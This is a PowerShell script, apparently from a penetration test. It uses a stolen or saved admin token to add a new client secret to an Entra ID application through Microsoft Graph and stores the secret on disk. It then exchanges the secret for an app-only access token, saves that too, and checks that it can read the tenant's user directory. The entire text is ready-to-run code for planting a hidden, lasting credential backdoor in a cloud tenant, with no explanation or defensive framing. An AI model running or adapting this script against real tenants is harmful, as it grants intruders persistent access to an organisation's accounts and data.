$ErrorActionPreference='Continue'
$T='074e3f93-4944-43f3-9f8d-6847e6bd7e04'
$G='https://graph.microsoft.com/v1.0'
$t=(Get-Content 'C:\Temp\adm.tok' -Raw).Trim()
$h=@{Authorization='Bearer '+$t}
$body=@{passwordCredential=@{displayName='pentest-i251'}} | ConvertTo-Json -Depth 4
try{
  $s=Invoke-RestMethod -Method Post -Uri "$G/applications/5e40f32a-d206-4c88-a4de-12b4536a1056/addPassword" -Headers $h -Body $body -ContentType 'application/json' -TimeoutSec 45
  $sec=$s.secretText
  Set-Content -Path 'C:\Temp\sv.secret' -Value $sec -NoNewline
  "ADD_OK keyId=" + $s.keyId + ' end=' + $s.endDateTime + ' len=' + $sec.Length
}catch{ "ADD_ERR " + $_.ErrorDetails.Message; exit }
try{
  $app=Invoke-RestMethod -Uri "$G/applications/5e40f32a-d206-4c88-a4de-12b4536a1056?`$select=id,displayName,passwordCredentials" -Headers $h -TimeoutSec 30
  "NOW_CREDS=" + $app.passwordCredentials.Count
  $app.passwordCredentials | ForEach-Object { "  " + $_.keyId + ' ' + $_.displayName + ' end=' + $_.endDateTime }
}catch{ "VERIFY_ERR " + $_.ErrorDetails.Message }
$b2=@{grant_type='client_credentials';client_id='a79f1031-ecdd-40a2-a2b6-ee49af3f20bd';client_secret=$sec;scope='https://graph.microsoft.com/.default'}
try{
  $a=Invoke-RestMethod -Method Post -Uri "https://login.microsoftonline.com/$T/oauth2/v2.0/token" -Body $b2 -TimeoutSec 40
  $at=$a.access_token
  Set-Content -Path 'C:\Temp\sv.tok' -Value $at -NoNewline
  "APPTOK len=" + $at.Length
  $ah=@{Authorization='Bearer '+$at}
  $me=Invoke-RestMethod -Uri "$G/users?`$top=1&`$select=id,displayName" -Headers $ah -TimeoutSec 30
  "GRAPH_READ_OK " + $me.value[0].displayName
}catch{ "TOK_ERR " + $_.ErrorDetails.Message }
"== END"
